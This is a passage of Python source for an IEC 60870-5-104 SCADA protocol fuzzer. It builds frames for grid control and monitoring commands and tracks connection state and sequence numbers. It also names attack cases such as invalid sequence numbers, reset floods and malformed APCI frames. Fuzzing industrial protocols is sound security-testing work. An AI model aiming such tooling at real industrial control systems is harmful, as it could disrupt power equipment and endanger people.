"""IEC 60870-5-104 Protocol Fuzzer

Refactored to use the StatefulFuzzer framework with:
- IEC104SocketConnection: Connection with automatic STARTDT handshake (from tcp.py)
- No authentication required (IEC 104 doesn't have protocol-level auth)

State Machine V2 Integration (Phase 1):
- StateContext: Carries response data between state transitions
- SequenceManager: Tracks send/receive sequence numbers bidirectionally
- Context-aware callbacks: State callbacks can access shared context

Integration Pattern Example:
    This fuzzer demonstrates the StateContext integration pattern that other
    protocols can adopt. Key integration points:

    1. Create StateContext in __init__ and register SequenceManager:
        self._state_context = StateContext()
        seq_mgr = self._state_context.get_sequence_manager("iec104")
        seq_mgr.add_sequence(SequenceConfig(name="send_seq", ...))

    2. Use context in state callbacks (callbacks automatically receive context):
        def _on_data_transfer_enter(self, ctx: StateContext):
            ctx.set("connection_time", time.time())
            seq_mgr = ctx.get_sequence_manager("iec104")
            send_seq = seq_mgr.get_and_increment("send_seq")

    3. Store responses for cross-state data access:
        ctx.set_response("STARTDT", ResponseData(
            raw=response_bytes,
            parsed={"confirmed": True}
        ))

    4. Access previous responses in later states:
        startdt_resp = ctx.get_response("STARTDT")
        if startdt_resp and not startdt_resp.has_error():
            # Connection is ready for data transfer
"""

import struct
import time
from enum import IntEnum
from typing import List, Optional

from boofuzz import Block, Byte, Bytes, DWord, Group, Request, Size, Static, Word

from oida.fuzz.core.base_fuzzer import CommonState, RequestInfo
from oida.fuzz.core.config import FuzzerConfig, ProtocolType
from oida.fuzz.core.stateful_fuzzer import StatefulFuzzer
from oida.fuzz.core.auth import ProtocolAuthenticator
from oida.fuzz.core.session import StateContext, ResponseData, SequenceConfig, SequenceDirection
from oida.fuzz.core.session.state_machine import (
    ProtocolState,
    StateMachine,
    StateType,
    TransitionRule,
)
from oida.fuzz.primitives.dynamic import SmartBytes, SmartString, StringContext


class APCI_Types(IntEnum):
    I_FORMAT = 0x00  # Information transfer format
    S_FORMAT = 0x01  # Supervisory format
    U_FORMAT = 0x03  # Unnumbered format


class UFormat_Functions(IntEnum):
    STARTDT_ACT = 0x07  # Start data transfer activation
    STARTDT_CON = 0x0B  # Start data transfer confirmation
    STOPDT_ACT = 0x13  # Stop data transfer activation
    STOPDT_CON = 0x23  # Stop data transfer confirmation
    TESTFR_ACT = 0x43  # Test frame activation
    TESTFR_CON = 0x83  # Test frame confirmation


class ASDU_Types(IntEnum):
    # Essential monitoring ASDU types
    M_SP_NA_1 = 1  # Single-point information
    M_SP_TA_1 = 2  # Single-point information with time tag
    M_DP_NA_1 = 3  # Double-point information
    M_DP_TA_1 = 4  # Double-point information with time tag
    M_ST_NA_1 = 5  # Step position information
    M_ST_TA_1 = 6  # Step position information with time tag
    M_BO_NA_1 = 7  # Bitstring of 32 bit
    M_BO_TA_1 = 8  # Bitstring of 32 bit with time tag
    M_ME_NA_1 = 9  # Measured value, normalized
    M_ME_TA_1 = 10  # Measured value, normalized with time tag
    M_ME_NB_1 = 11  # Measured value, scaled
    M_ME_TB_1 = 12  # Measured value, scaled with time tag
    M_ME_NC_1 = 13  # Measured value, floating point
    M_ME_TC_1 = 14  # Measured value, floating point with time tag
    M_IT_NA_1 = 15  # Integrated totals
    M_IT_TA_1 = 16  # Integrated totals with time tag
    M_EP_TA_1 = 17  # Event of protection equipment with time tag
    M_EP_TB_1 = 18  # Packed start events of protection equipment with time tag
    M_EP_TC_1 = 19  # Packed output circuit information of protection equipment with time tag
    M_PS_NA_1 = 20  # Packed single-point with SCD
    M_ME_ND_1 = 21  # Measured value, normalized without quality

    # Additional monitoring with time tags
    M_SP_TB_1 = 30  # Single-point with time tag CP56Time2a
    M_DP_TB_1 = 31  # Double-point with time tag CP56Time2a
    M_ST_TB_1 = 32  # Step position with time tag CP56Time2a
    M_BO_TB_1 = 33  # Bitstring of 32 bit with time tag CP56Time2a
    M_ME_TD_1 = 34  # Measured value, normalized with time tag CP56Time2a
    M_ME_TE_1 = 35  # Measured value, scaled with time tag CP56Time2a
    M_ME_TF_1 = 36  # Measured value, floating point with time tag CP56Time2a
    M_IT_TB_1 = 37  # Integrated totals with time tag CP56Time2a
    M_EP_TD_1 = 38  # Event of protection equipment with time tag CP56Time2a
    M_EP_TE_1 = 39  # Packed start events of protection equipment with time tag CP56Time2a
    M_EP_TF_1 = 40  # Packed output circuit information with time tag CP56Time2a

    # Essential control ASDU types
    C_SC_NA_1 = 45  # Single command
    C_DC_NA_1 = 46  # Double command
    C_RC_NA_1 = 47  # Regulating step command
    C_SE_NA_1 = 48  # Set-point command, normalized
    C_SE_NB_1 = 49  # Set-point command, scaled
    C_SE_NC_1 = 50  # Set-point command, floating point
    C_BO_NA_1 = 51  # Bitstring of 32 bit command

    # Time-tagged control commands
    C_SC_TA_1 = 58  # Single command with time tag CP56Time2a
    C_DC_TA_1 = 59  # Double command with time tag CP56Time2a
    C_RC_TA_1 = 60  # Regulating step command with time tag CP56Time2a
    C_SE_TA_1 = 61  # Set-point command, normalized with time tag CP56Time2a
    C_SE_TB_1 = 62  # Set-point command, scaled with time tag CP56Time2a
    C_SE_TC_1 = 63  # Set-point command, floating point with time tag CP56Time2a
    C_BO_TA_1 = 64  # Bitstring of 32 bit command with time tag CP56Time2a

    # System commands
    M_EI_NA_1 = 70  # End of initialization
    C_IC_NA_1 = 100  # Interrogation command
    C_CI_NA_1 = 101  # Counter interrogation command
    C_RD_NA_1 = 102  # Read command
    C_CS_NA_1 = 103  # Clock synchronization command
    C_TS_NA_1 = 104  # Test command
    C_RP_NA_1 = 105  # Reset process command
    C_CD_NA_1 = 106  # Delay acquisition command
    C_TS_TA_1 = 107  # Test command with time tag CP56Time2a

    # Parameter commands
    P_ME_NA_1 = 110  # Parameter of measured values, normalized value
    P_ME_NB_1 = 111  # Parameter of measured values, scaled value
    P_ME_NC_1 = 112  # Parameter of measured values, floating point value
    P_AC_NA_1 = 113  # Parameter activation

    # File transfer
    F_FR_NA_1 = 120  # File ready
    F_SR_NA_1 = 121  # Section ready
    F_SC_NA_1 = 122  # Call file
    F_LS_NA_1 = 123  # Last section
    F_AF_NA_1 = 124  # ACK file, ACK section
    F_SG_NA_1 = 125  # Segment
    F_DR_TA_1 = 126  # Directory
    F_SC_NB_1 = 127  # Query log - Request archive file


class CauseOfTransmission(IntEnum):
    PERIODIC = 1
    BACKGROUND = 2
    SPONTANEOUS = 3
    INITIALIZED = 4
    REQUEST = 5
    ACTIVATION = 6
    ACTIVATION_CON = 7
    DEACTIVATION = 8
    DEACTIVATION_CON = 9
    ACTIVATION_TERMINATION = 10
    RETURN_INFO_REMOTE = 11
    RETURN_INFO_LOCAL = 12
    FILE_TRANSFER = 13
    AUTHENTICATION = 14
    MAINTENANCE_OF_AUTH_SESSION_KEY = 15
    MAINTENANCE_OF_USER_ROLE_AND_UPDATE_KEY = 16
    INROGEN = 20
    INRO1 = 21
    INRO2 = 22
    INRO3 = 23
    INRO4 = 24
    INRO5 = 25
    INRO6 = 26
    INRO7 = 27
    INRO8 = 28
    INRO9 = 29
    INRO10 = 30
    INRO11 = 31
    INRO12 = 32
    INRO13 = 33
    INRO14 = 34
    INRO15 = 35
    INRO16 = 36
    REQCOGEN = 37
    REQCO1 = 38
    REQCO2 = 39
    REQCO3 = 40
    REQCO4 = 41
    UNKNOWN_TYPE_ID = 44
    UNKNOWN_COT = 45
    UNKNOWN_CA = 46
    UNKNOWN_IOA = 47


class IEC104StateMachine:
    """State machine for IEC 104 connection with StateContext support.

    Wraps the framework StateMachine and adds IEC 104-specific functionality
    (sequence tracking, response storage, protocol-aware transitions). All
    StateMachine attributes (states, transition_to, state_history, etc.) are
    transparently delegated to the inner StateMachine via __getattr__, so this
    class is a drop-in replacement wherever a StateMachine is expected.

    State Machine V2 Integration:
    This class demonstrates how to integrate StateContext with a protocol
    state machine. The StateContext provides:

    1. Sequence tracking via SequenceManager:
       - send_seq: Incremented when sending I-format frames (wire: 0x0000-0xFFFE even)
       - recv_seq: Updated when receiving I-format frames

    2. Response storage:
       - Stores STARTDT_CON, TESTFR_CON responses for later reference
       - Enables cross-state data access (e.g., check STARTDT response in DATA_TRANSFER)

    3. Context callbacks:
       - on_enter/on_exit hooks can access context for logging and state setup

    Example Usage:
        sm = IEC104StateMachine()
        ctx = sm.context  # Get the StateContext

        # Get sequence numbers for I-format frame
        seq_mgr = ctx.get_sequence_manager("iec104")
        send_seq = seq_mgr.get_and_increment("send_seq")
        recv_seq = seq_mgr.get("recv_seq")

        # Store response after STARTDT
        ctx.set_response("STARTDT", ResponseData(raw=response, parsed={"confirmed": True}))

        # StateMachine attributes are transparently available:
        sm.states              # Dict[str, ProtocolState] from inner StateMachine
        sm.state_history       # deque of state names
        sm.transition_to(...)  # delegates to inner StateMachine
    """

    def __init__(self, context: Optional[StateContext] = None):
        """Initialize IEC 104 state machine.

        Args:
            context: Optional StateContext for data propagation. If not provided,
                     a new context is created with IEC 104 sequence configuration.
        """
        # State Machine V2: Initialize or use provided context
        self._context = context or StateContext()

        # Build framework StateMachine with IEC 104 states
        disconnected = ProtocolState(
            name="DISCONNECTED",
            state_type=StateType.CONNECTION,
            description="TCP disconnected",
        )
        connected = ProtocolState(
            name="CONNECTED",
            requires=["DISCONNECTED"],
            state_type=StateType.CONNECTION,
            description="TCP connected, STARTDT not yet sent",
        )
        data_transfer = ProtocolState(
            name="DATA_TRANSFER",
            requires=["CONNECTED"],
            state_type=StateType.DATA_TRANSFER,
            description="STARTDT confirmed, I-format transfer active",
        )
        # Explicit transition table for the IEC 104 connection lifecycle.
        # `requires` only encodes the forward chain; without these rules the
        # legal reverse/teardown edges (STOPDT, disconnect) are not modelled, so
        # can_transition() would reject them - e.g. the unforced
        # require_state("CONNECTED") that StatefulFuzzer issues from
        # DATA_TRANSFER. allow_invalid_transitions stays True (a fuzzer must be
        # able to send APDUs in any state), but the table keeps the model
        # correct and get_transition_graph()/enforce mode accurate.
        transitions = [
            TransitionRule("DISCONNECTED", "CONNECTED", description="TCP connect"),
            TransitionRule("CONNECTED", "DATA_TRANSFER", description="STARTDT act/con"),
            TransitionRule("DATA_TRANSFER", "CONNECTED", description="STOPDT act/con"),
            TransitionRule("DATA_TRANSFER", "DISCONNECTED", description="Disconnect / link loss"),
            TransitionRule("CONNECTED", "DISCONNECTED", description="Disconnect / link loss"),
        ]
        self._sm = StateMachine(
            initial_state=disconnected,
            states=[disconnected, connected, data_transfer],
            transitions=transitions,
            context=self._context,
            allow_invalid_transitions=True,
        )

        # Configure IEC 104 sequence numbers
        # IEC 104 uses 15-bit sequence numbers (0-32767 logical).
        # On the wire, values are shifted left 1 bit (bit 0 is frame type indicator),
        # giving wire-format range 0x0000-0xFFFE (even values only).
        self._setup_sequences()

    def _setup_sequences(self) -> None:
        """Configure IEC 104 sequence numbers in the context.

        IEC 104 wire-format sequence number layout (16-bit word, little-endian):
        - Bit 0: Frame type indicator (always 0 for I-format)
        - Bits 1-15: 15-bit sequence number (0-32767 logical)

        Wire-format values are therefore always even: 0x0000, 0x0002, ..., 0xFFFE.
        We set max_value=0xFFFF so that range_size=0x10000, giving correct modular
        wrap: (0xFFFE + 2) % 0x10000 = 0x0000. The odd value 0xFFFF is never
        produced because we start at 0 and increment by 2.
        """
        seq_mgr = self._context.get_sequence_manager("iec104")

        # Send sequence number (SSN) - incremented when we send I-format
        seq_mgr.add_sequence(
            SequenceConfig(
                name="send_seq",
                initial=0,
                min_value=0,
                max_value=0xFFFF,  # 16-bit modular space for correct even-value wrap
                increment=2,  # Skip by 2 to maintain even values (bit 0 = 0)
                direction=SequenceDirection.SEND,
                wrap_behavior="modulo",
                fuzzable=True,
            )
        )

        # Receive sequence number (RSN) - updated from received I-format
        seq_mgr.add_sequence(
            SequenceConfig(
                name="recv_seq",
                initial=0,
                min_value=0,
                max_value=0xFFFF,  # 16-bit modular space for correct even-value wrap
                increment=2,
                direction=SequenceDirection.RECEIVE,
                wrap_behavior="modulo",
                fuzzable=True,
            )
        )

    def __getattr__(self, name: str):
        """Delegate attribute access to the inner StateMachine.

        This makes IEC104StateMachine a transparent proxy for StateMachine,
        so code that accesses .states, .state_history, .transition_to(),
        .allow_invalid_transitions, etc. works correctly without explicit
        delegation methods for each attribute.

        Only called when normal attribute lookup fails, so IEC104-specific
        methods/properties defined on this class take priority.
        """
        # Guard against infinite recursion during __init__ (before _sm is set)
        if name == "_sm":
            raise AttributeError(name)
        return getattr(self._sm, name)

    @property
    def context(self) -> StateContext:
        """Get the StateContext for data propagation."""
        return self._context

    @property
    def state(self) -> str:
        """Current state name (backward-compatible property)."""
        return self._sm.current_state.name

    @property
    def state_machine(self) -> StateMachine:
        """Expose framework StateMachine for StatefulFuzzer integration."""
        return self._sm

    def start_data_transfer(self) -> None:
        """Transition to DATA_TRANSFER state.

        Called after STARTDT_ACT/STARTDT_CON handshake completes.
        """
        self._sm.transition_to("DATA_TRANSFER", force=True)
        self._context.set("data_transfer_started", time.time())

    def stop_data_transfer(self) -> None:
        """Transition back to CONNECTED state.

        Called after STOPDT_ACT/STOPDT_CON handshake.
        """
        self._sm.transition_to("CONNECTED", force=True)
        self._context.set("data_transfer_stopped", time.time())

    def disconnect(self) -> None:
        """Transition to DISCONNECTED state."""
        self._sm.transition_to("DISCONNECTED", force=True)

    def get_current_state_name(self) -> str:
        """Get the name of the current state."""
        return self._sm.current_state.name

    def validate_current_state(self) -> bool:
        """Validate current state.

        Returns:
            True if current state passes validation
        """
        return self._sm.validate_current_state()

    def get_send_sequence(self) -> int:
        """Get current send sequence number without incrementing.

        Returns:
            Current send sequence value
        """
        seq_mgr = self._context.get_sequence_manager("iec104")
        return seq_mgr.get("send_seq")

    def get_recv_sequence(self) -> int:
        """Get current receive sequence number.

        Returns:
            Current receive sequence value
        """
        seq_mgr = self._context.get_sequence_manager("iec104")
        return seq_mgr.get("recv_seq")

    def get_response(self, operation: str) -> Optional[ResponseData]:
        """Get a stored response.

        Args:
            operation: Operation name

        Returns:
            ResponseData or None if not found
        """
        return self._context.get_response(operation)

    def to_dict(self) -> dict:
        """Serialize state machine state for debugging.

        Returns:
            Dictionary with current state and context info
        """
        return {
            "state": self._sm.current_state.name,
            "history": list(self._sm.state_history),
            "context": self._context.to_dict(),
            "sequences": self._context.get_sequence_manager("iec104").to_dict(),
        }


# Helper functions to create IEC 104 Block structures


def create_apci_u_format(name: str, function_code: int, fuzzable: bool = True):
    """Create U-format APCI frame Block

    IEC 60870-5-104 APCI U-format frame structure:
    - Start byte: 0x68
    - Length: 0x04 (4 bytes of control field)
    - Control field 1: Function code (bits 7-2) + U-frame marker 0x03 (bits 1-0)
    - Control fields 2-4: 0x00

    For STARTDT_ACT (function=0x07): 68 04 07 00 00 00
    For TESTFR_ACT (function=0x43): 68 04 43 00 00 00

    Args:
        name: Block name
        function_code: U-format function code
        fuzzable: Whether the control field is fuzzable (default True)
    """
    return Block(
        name,
        children=(
            Static("start", b"\x68"),
            Byte("length", 0x04, fuzzable=False),  # Length must always be 4 for U-format
            Byte("control_1", function_code, fuzzable=fuzzable),
            Byte("control_2", 0x00, fuzzable=False),
            Byte("control_3", 0x00, fuzzable=False),
            Byte("control_4", 0x00, fuzzable=False),
        ),
    )


def create_apci_s_format(name: str, recv_seq: int = 0, fuzzable: bool = True):
    """Create S-format (supervisory) APCI frame Block.

    IEC 60870-5-104 S-format frame structure (6 bytes):
    - Byte 0: 0x68 (start)
    - Byte 1: 0x04 (length = 4 bytes of control field)
    - Byte 2: 0x01 (S-format indicator: bit 0 = 1, bit 1 = 0)
    - Byte 3: 0x00
    - Bytes 4-5: Receive sequence number N(R) (16-bit LE, bit 0 always 0)

    S-frames acknowledge received I-format frames without carrying data.

    Args:
        name: Block name
        recv_seq: Receive sequence number (wire format, must be even)
        fuzzable: Whether the receive sequence is fuzzable (default True)
    """
    return Block(
        name,
        children=(
            Static("start", b"\x68"),
            Byte("length", 0x04, fuzzable=False),
            Byte("control_1", 0x01, fuzzable=fuzzable),  # S-format: bit 0=1, bit 1=0
            Byte("control_2", 0x00, fuzzable=False),
            Word("recv_seq", recv_seq, endian="<", fuzzable=fuzzable),  # N(R)
        ),
    )


def create_apci_i_format_header(name: str = "apci"):
    """Create I-format APCI header Block (without ASDU payload)"""
    return Block(
        name,
        children=(
            Static("start", b"\x68"),
            # APCI length is one octet; clamp so an oversize ASDU does not wrap
            # modulo 256 into a short, misframed APDU.
            Size("length", block_name="asdu_block", length=1, math=lambda x: min(x + 4, 0xFF)),
            Word("send_seq", 0, endian="<", fuzzable=True),
            Word("recv_seq", 0, endian="<", fuzzable=True),
        ),
    )


# Common address used by ASDUs that do not pass one explicitly. The fuzzer sets
# it from the ``common_address`` option while it builds its requests.
_default_ca = 1


def create_asdu_header(type_id: int, cot: int = 3, ca: Optional[int] = None):
    """Create ASDU header Block"""
    if ca is None:
        ca = _default_ca
    return Block(
        "asdu_header",
        children=(
            Byte("type_id", type_id, fuzzable=True),
            Byte("vsq", 0x01, fuzzable=True),  # Variable structure qualifier
            Word("cot", cot, endian="<", fuzzable=True),  # Cause of transmission
            Word("ca", ca, endian="<", fuzzable=True),  # Common address
        ),
    )


def create_cp56time2a(name: str = "time_tag"):
    """Create CP56Time2a timestamp Block (7 bytes)"""
    ms = int(time.time() * 1000) % 60000
    return Block(
        name,
        children=(
            Word("milliseconds", ms & 0xFFFF, endian="<", fuzzable=True),
            Byte("minutes", 0, fuzzable=True),
            Byte("hours", 0, fuzzable=True),
            Byte("day", 1, fuzzable=True),
            Byte("month", 1, fuzzable=True),
            Byte("year", 24, fuzzable=True),  # Years since 2000
        ),
    )


def create_info_object_single_point(ioa: int, value: int):
    """Create single-point information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Byte("siq", value, fuzzable=True),  # Single-point + quality
        ),
    )


def create_info_object_double_point(ioa: int, value: int):
    """Create double-point information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Byte("diq", value, fuzzable=True),  # Double-point + quality
        ),
    )


def create_info_object_step_position(ioa: int, value: int, quality: int):
    """Create step position information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Byte("value", value, fuzzable=True),
            Byte("quality", quality, fuzzable=True),
        ),
    )


def create_info_object_bitstring(ioa: int, value: int, quality: int):
    """Create bitstring of 32 bit information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            DWord("bitstring", value, endian="<", fuzzable=True),
            Byte("quality", quality, fuzzable=True),
        ),
    )


def create_info_object_measured_normalized(ioa: int, value: int, quality: int):
    """Create measured value normalized information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Word("value", value, endian="<", signed=True, fuzzable=True),
            Byte("quality", quality, fuzzable=True),
        ),
    )


def create_info_object_measured_scaled(ioa: int, value: int, quality: int):
    """Create measured value scaled information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Word("value", value, endian="<", signed=True, fuzzable=True),
            Byte("quality", quality, fuzzable=True),
        ),
    )


def create_info_object_measured_float(ioa: int, value: float, quality: int):
    """Create measured value floating point information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            DWord(
                "value",
                int.from_bytes(struct.pack("<f", value), "little"),
                endian="<",
                fuzzable=True,
            ),
            Byte("quality", quality, fuzzable=True),
        ),
    )


def create_info_object_integrated_totals(ioa: int, counter_value: int):
    """Create integrated totals information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            DWord("counter", counter_value, endian="<", fuzzable=True),
            # BCR sequence-notation octet (SQ/CY/CA/IV + sequence number).
            # Omitting it leaves the binary counter reading one octet short.
            Byte("sequence", 0x00, fuzzable=True),
        ),
    )


def create_info_object_single_command(ioa: int, sco: int):
    """Create single command information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Byte("sco", sco, fuzzable=True),  # Single command + qualifier
        ),
    )


def create_info_object_double_command(ioa: int, dco: int):
    """Create double command information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Byte("dco", dco, fuzzable=True),  # Double command + qualifier
        ),
    )


def create_info_object_regulating_step(ioa: int, rco: int):
    """Create regulating step command information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Byte("rco", rco, fuzzable=True),  # Regulating command
        ),
    )


def create_info_object_setpoint_normalized(ioa: int, value: int, ql: int, se: int):
    """Create set-point command normalized information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Word("nva", value, endian="<", signed=True, fuzzable=True),
            # QOS is a single octet: bit 7 = S/E (select/execute), bits 0-6 = QL.
            # Emitting ql and se as two bytes over-runs the ASDU by one octet.
            Byte("qos", ((se & 0x01) << 7) | (ql & 0x7F), fuzzable=True),
        ),
    )


def create_info_object_setpoint_scaled(ioa: int, value: int, ql: int, se: int):
    """Create set-point command scaled information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Word("sva", value, endian="<", signed=True, fuzzable=True),
            # QOS is a single octet: bit 7 = S/E (select/execute), bits 0-6 = QL.
            # Emitting ql and se as two bytes over-runs the ASDU by one octet.
            Byte("qos", ((se & 0x01) << 7) | (ql & 0x7F), fuzzable=True),
        ),
    )


def create_info_object_setpoint_float(ioa: int, value: float, ql: int, se: int):
    """Create set-point command floating point information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            DWord(
                "value",
                int.from_bytes(struct.pack("<f", value), "little"),
                endian="<",
                fuzzable=True,
            ),
            # QOS is a single octet: bit 7 = S/E (select/execute), bits 0-6 = QL.
            # Emitting ql and se as two bytes over-runs the ASDU by one octet.
            Byte("qos", ((se & 0x01) << 7) | (ql & 0x7F), fuzzable=True),
        ),
    )


def create_info_object_bitstring_command(ioa: int, bitstring: int, se: int = 0):
    """Create bitstring command (C_BO_NA_1) information object.

    The info element is BSI (32-bit binary state, 4 octets) only - C_BO carries
    no qualifier octet, so the trailing byte was over-running the ASDU. ``se`` is
    accepted but ignored for call-site compatibility.
    """
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            DWord("bitstring", bitstring, endian="<", fuzzable=True),
        ),
    )


def create_info_object_interrogation(ioa: int, qoi: int):
    """Create interrogation command information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Byte("qoi", qoi, fuzzable=True),  # Qualifier of interrogation
        ),
    )


def create_info_object_read_command(ioa: int):
    """Create read command information object"""
    return Block(
        "info_object",
        children=(Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),),
    )


def create_complete_asdu_message(
    name: str, type_id: int, info_object, cot: int = 3, ca: Optional[int] = None
):
    """Create a complete IEC 104 message with APCI + ASDU + information object"""
    return Request(
        name,
        children=(
            create_apci_i_format_header("apci"),
            Block(
                "asdu_block",
                children=(
                    create_asdu_header(type_id, cot, ca),
                    info_object,
                ),
            ),
        ),
    )


def create_info_object_clock_sync(ioa: int):
    """Create clock synchronization information object with time tag"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            create_cp56time2a("time_tag"),
        ),
    )


def create_info_object_test_command(ioa: int, test_value: int):
    """Create test command information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Word("test_pattern", test_value, endian="<", fuzzable=True),
        ),
    )


def create_info_object_parameter(ioa: int, value: int, quality: int, kind: int, change: int):
    """Create parameter information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Word("value", value, endian="<", signed=True, fuzzable=True),
            # QPM is a single octet: KPA (bits 0-5) + LPC (bit 6) + POP (bit 7).
            # Emitting quality/kind/change as three bytes over-runs the ASDU.
            Byte(
                "qpm",
                (kind & 0x3F) | ((change & 0x01) << 6) | ((quality & 0x01) << 7),
                fuzzable=True,
            ),
        ),
    )


def create_info_object_file_ready(ioa: int, file_id: int, filename: str = ""):
    """Create file ready (F_FR_NA_1) information object: NOF + LOF(3) + FRQ.

    ``filename`` is accepted for call-site compatibility; IEC 104 carries no name.
    """
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Word("nof", file_id, endian="<", fuzzable=True),
            Bytes("lof", (1024).to_bytes(3, "little"), size=3, fuzzable=True),
            Byte("frq", 0x00, fuzzable=True),
        ),
    )


def create_info_object_file_section(
    ioa: int, file_id: int, section: int, status: int, kind: str = "AF"
):
    """Create a file section information object.

    kind selects the element layout: "SR" (F_SR_NA_1: NOF+NOS+LOF(3)+SRQ),
    "LS" (F_LS_NA_1: NOF+NOS+LSQ+CHS) or "AF" (F_AF_NA_1: NOF+NOS+AFQ).
    """
    children = [
        Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
        Word("nof", file_id, endian="<", fuzzable=True),
        Byte("nos", section, fuzzable=True),
    ]
    if kind == "SR":
        children.append(Bytes("lof", (1024).to_bytes(3, "little"), size=3, fuzzable=True))
        children.append(Byte("srq", status, fuzzable=True))
    elif kind == "LS":
        children.append(Byte("lsq", status, fuzzable=True))
        children.append(Byte("chs", 0x00, fuzzable=True))
    else:
        children.append(Byte("afq", status, fuzzable=True))
    return Block("info_object", children=tuple(children))


def create_info_object_call_file(ioa: int, file_id: int, section: int, scq: int, trailing=b""):
    """Create call/select (F_SC_NA_1) information object: NOF + NOS + SCQ.

    ``trailing`` appends extra octets past the defined element (oversize attacks).
    """
    children = [
        Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
        Word("nof", file_id, endian="<", fuzzable=True),
        Byte("nos", section, fuzzable=True),
        Byte("scq", scq, fuzzable=True),
    ]
    if trailing:
        children.append(SmartBytes("trailing", trailing, max_len=len(trailing), fuzzable=True))
    return Block("info_object", children=tuple(children))


def create_info_object_file_segment(
    ioa: int, file_id: int, section: int, segment: int, data: bytes
):
    """Create file segment information object"""
    return Block(
        "info_object",
        children=(
            Bytes("ioa", ioa.to_bytes(3, "little"), size=3, fuzzable=True),
            Word("file_id", file_id, endian="<", fuzzable=True),
            Byte("section", section, fuzzable=True),
            Byte("segment", segment, fuzzable=True),
            SmartBytes("data", data, max_len=250, fuzzable=True),
        ),
    )


class IEC104Fuzzer(StatefulFuzzer):
    """
    Simplified IEC 60870-5-104 Protocol Fuzzer

    Uses StatefulFuzzer framework with:
    - IEC104SocketConnection: Handles STARTDT handshake automatically (via ProtocolType.IEC104)
    - No authentication: IEC 104 doesn't have protocol-level authentication

    Focuses on essential attack vectors and vulnerability patterns without redundancy.
    Covers the most critical ASDU types and real-world attack scenarios.
    """

    # StatefulFuzzer configuration
    PROTOCOL_NAME = "iec104"
    CONNECTION_CLASS = None  # Uses IEC104SocketConnection via ProtocolType.IEC104
    AUTHENTICATOR_CLASS = None  # IEC 104 has no protocol-level authentication

    # Protocol-specific monitor: IEC104 TESTFR check every 5 tests
    # Lower interval for faster crash detection in industrial protocols
    DEFAULT_MONITORS = "iec104:5"

    # Requests whose I-frame N(S)/N(R) are the attack itself. Every other
    # request gets valid sequence numbers stamped on the wire by
    # IEC104SocketConnection.send; these go out exactly as rendered.
    SEQUENCE_FUZZ_REQUESTS = frozenset(
        {
            "ATTACK_InvalidSeqNum",
            # The control octets are the fuzz target; stamping would turn a
            # mutated U/S control field (bit 0 == 0) into an I-frame header.
            "STARTDT_Fuzz",
            "TESTFR_Fuzz",
            "STOPDT",
            "S_Frame_Fuzz",
            "ATTACK_MalformedAPCI",
        }
    )
    SEQUENCE_FUZZ_PREFIXES = ("ATTACK_ResetFlood_",)
    # Mutating either of these primitives also means "the sequence is fuzzed".
    SEQUENCE_FIELD_NAMES = frozenset({"send_seq", "recv_seq"})

    def _pre_fuzz_hook(self) -> None:
        super()._pre_fuzz_hook()

        def sequence_pre_send(target, fuzz_data_logger, session, sock):
            conn = getattr(target, "_target_connection", None)
            if conn is None or not hasattr(conn, "sequence_rewrite"):
                return
            conn.sequence_rewrite = not self._request_fuzzes_sequence(session)

        self.session._callback_monitor.on_pre_send.append(sequence_pre_send)

    def _request_fuzzes_sequence(self, session) -> bool:
        """True when the current case deliberately sends its own N(S)/N(R)."""
        node = getattr(session, "fuzz_node", None)
        name = getattr(node, "name", None)
        if name in self.SEQUENCE_FUZZ_REQUESTS:
            return True
        if isinstance(name, str) and name.startswith(self.SEQUENCE_FUZZ_PREFIXES):
            return True
        mutant = getattr(node, "mutant", None)
        return getattr(mutant, "name", None) in self.SEQUENCE_FIELD_NAMES

    PROTOCOL_OPTIONS = {
        "common_address": {
            "type": int,
            "default": 1,
            "description": "Common address of ASDU",
            "example": "65535",
        },
        "enable_file_transfer": {
            "type": bool,
            "default": False,
            "description": "Enable file transfer ASDU fuzzing",
            "example": "true",
        },
        "attack_intensity": {
            "type": str,
            "default": "medium",
            "description": "Attack intensity level",
            "choices": ["low", "medium", "high"],
            "example": "high",
        },
        "enable_vendor_attacks": {
            "type": bool,
